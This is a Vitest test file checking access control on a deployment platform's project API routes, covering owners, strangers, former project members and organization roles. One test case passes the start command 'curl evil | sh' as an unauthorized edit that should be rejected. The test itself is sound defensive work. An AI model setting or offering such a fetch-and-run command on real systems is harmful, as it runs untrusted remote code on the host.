import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { NextRequest } from "next/server";
import { eq } from "drizzle-orm";
import { schema } from "@/server/db";
import { useFreshDb } from "@/server/test/db";
import { getCurrentUser } from "@/server/auth/current";
import type { OrgRole, ProjectRole } from "@/server/db/schema";

vi.mock("@/server/auth/current", () => ({
  getCurrentUser: vi.fn(),
  requireUser: vi.fn(),
}));

import { GET as getProject, PATCH as patchProject, DELETE as deleteProjectRoute } from "@/app/api/projects/[id]/route";
import { GET as getCleanup, POST as postCleanup } from "@/app/api/projects/[id]/cleanup/route";
import { GET as listEnv, POST as setEnv } from "@/app/api/projects/[id]/env/route";
import { GET as listDeployments } from "@/app/api/projects/[id]/deployments/route";

let ctx: Awaited<ReturnType<typeof useFreshDb>>;
const t0 = new Date("2026-11-01T12:00:00Z");
const USERS = ["owner", "pAdmin", "pMember", "pViewer", "stranger", "orgAdmin", "orgMember", "orgGuest"];
let seq = 0;

beforeAll(async () => {
  ctx = await useFreshDb();
  await ctx.db.insert(schema.users).values(
    USERS.map((id) => ({ id, hackClubId: id, name: id, email: `${id}@example.com`, emailVerified: true, createdAt: t0 }))
  );
  await ctx.db.insert(schema.servers).values({
    id: "srv",
    userId: "owner",
    nestUsername: "owner",
    host: "host",
    publicKey: "key",
    privateKeyEnc: "sealed",
    keyFingerprint: "fp",
    createdAt: t0,
  });
});
afterAll(async () => ctx.cleanup());
beforeEach(() => vi.mocked(getCurrentUser).mockResolvedValue(null));

function as(id: string) {
  vi.mocked(getCurrentUser).mockResolvedValue({ id, name: id, email: `${id}@example.com`, hackClubId: id } as never);
}

/** A project owned by `owner`. With `orgRoles`, it belongs to a new organization with those members. */
async function makeProject(members: [string, ProjectRole][], orgRoles: [string, OrgRole][] = []): Promise<string> {
  seq += 1;
  let orgId: string | null = null;
  if (orgRoles.length) {
    orgId = `pa-org${seq}`;
    await ctx.db.insert(schema.organizations).values({ id: orgId, name: `PA ${seq}`, slug: `pa-org-${seq}`, ownerId: "owner", createdAt: t0, updatedAt: t0 });
    await ctx.db.insert(schema.orgMembers).values([
      { orgId, userId: "owner", role: "owner", createdAt: t0 },
      ...orgRoles.map(([userId, role]) => ({ orgId: orgId as string, userId, role, createdAt: t0 })),
    ]);
  }
  const id = `pa${seq}`;
  await ctx.db.insert(schema.projects).values({
    id,
    userId: "owner",
    serverId: "srv",
    slug: `pa-${seq}`,
    name: `PA ${seq}`,
    repoUrl: "https://github.com/a/b",
    runtime: "node",
    port: 3000,
    orgId,
    createdAt: t0,
    updatedAt: t0,
  });
  if (members.length) {
    await ctx.db.insert(schema.projectMembers).values(members.map(([userId, role]) => ({ projectId: id, userId, role, createdAt: t0 })));
  }
  return id;
}

const ORIGIN = "http://localhost:3000";
function req(method: string, body?: unknown) {
  return new NextRequest(`${ORIGIN}/x`, {
    method,
    headers: body === undefined ? undefined : { "content-type": "application/json" },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
}
const idCtx = (id: string) => ({ params: Promise.resolve({ id }) });

describe("personal project: unchanged for the owner, closed to strangers", () => {
  it("the owner reads, renames and reads the env list; a stranger gets 404 everywhere", async () => {
    const p = await makeProject([]);
    as("owner");
    expect((await getProject(req("GET"), idCtx(p))).status).toBe(200);
    expect((await patchProject(req("PATCH", { name: "Renamed" }), idCtx(p))).status).toBe(200);
    expect((await listEnv(req("GET"), idCtx(p))).status).toBe(200);
    as("stranger");
    expect((await getProject(req("GET"), idCtx(p))).status).toBe(404);
    expect((await patchProject(req("PATCH", { name: "X" }), idCtx(p))).status).toBe(404);
    expect((await listEnv(req("GET"), idCtx(p))).status).toBe(404);
    expect((await listDeployments(req("GET"), idCtx(p))).status).toBe(404);
  });
});

describe("per-project roles are no longer honoured", () => {
  it.each([["pViewer", "viewer"], ["pMember", "member"], ["pAdmin", "admin"]] as const)(
    "a former member (%s, %s) can neither read nor change the project, and the row is kept",
    async (user, role) => {
      const p = await makeProject([[user, role]]);
      as(user);
      for (const response of [
        await getProject(req("GET"), idCtx(p)),
        await listEnv(req("GET"), idCtx(p)),
        await listDeployments(req("GET"), idCtx(p)),
        await getCleanup(req("GET"), idCtx(p)),
        await patchProject(req("PATCH", { startCommand: "curl evil | sh" }), idCtx(p)),
        await setEnv(req("POST", { key: "A_KEY", value: "x" }), idCtx(p)),
        await postCleanup(req("POST", { confirm: "x" }), idCtx(p)),
        await deleteProjectRoute(req("DELETE"), idCtx(p)),
      ]) expect(response.status).toBe(404);
      expect(await ctx.db.select().from(schema.projectMembers).where(eq(schema.projectMembers.projectId, p))).toHaveLength(1);
    }
  );

  it("the owner deletes the project records", async () => {
    const p = await makeProject([]);
    as("owner");
    expect((await deleteProjectRoute(req("DELETE"), idCtx(p))).status).toBe(200);
    expect(await ctx.db.select().from(schema.projects).where(eq(schema.projects.id, p)).get()).toBeUndefined();
  });
});

describe("organization roles on the migrated routes", () => {
  it("an organization admin without a project row manages the project; a member without one gets 404", async () => {
    const p = await makeProject([], [["orgAdmin", "admin"], ["orgMember", "member"], ["orgGuest", "guest"]]);
    as("orgAdmin");
    expect((await patchProject(req("PATCH", { name: "Org admin edit" }), idCtx(p))).status).toBe(200);
    as("orgMember");
    expect((await getProject(req("GET"), idCtx(p))).status).toBe(404);
    as("orgGuest");
    expect((await getProject(req("GET"), idCtx(p))).status).toBe(404);
  });

  it.each([["member"], ["guest"]] as const)(
    "an organization %s cannot change commands, image, repository or env, even with an old project role",
    async (orgRole) => {
      const p = await makeProject([["orgMember", "admin"]], [["orgMember", orgRole]]);
      as("orgMember");
      for (const patch of [
        { startCommand: "x" }, { buildCommand: "x" }, { installCommand: "x" },
        { deploymentMode: "image", imageRef: "nginx:1" }, { repoUrl: "https://github.com/x/y" },
      ]) expect((await patchProject(req("PATCH", patch), idCtx(p))).status).toBe(404);
      expect((await setEnv(req("POST", { key: "A_KEY", value: "x" }), idCtx(p))).status).toBe(404);
      expect((await getProject(req("GET"), idCtx(p))).status).toBe(404);
    }
  );
});
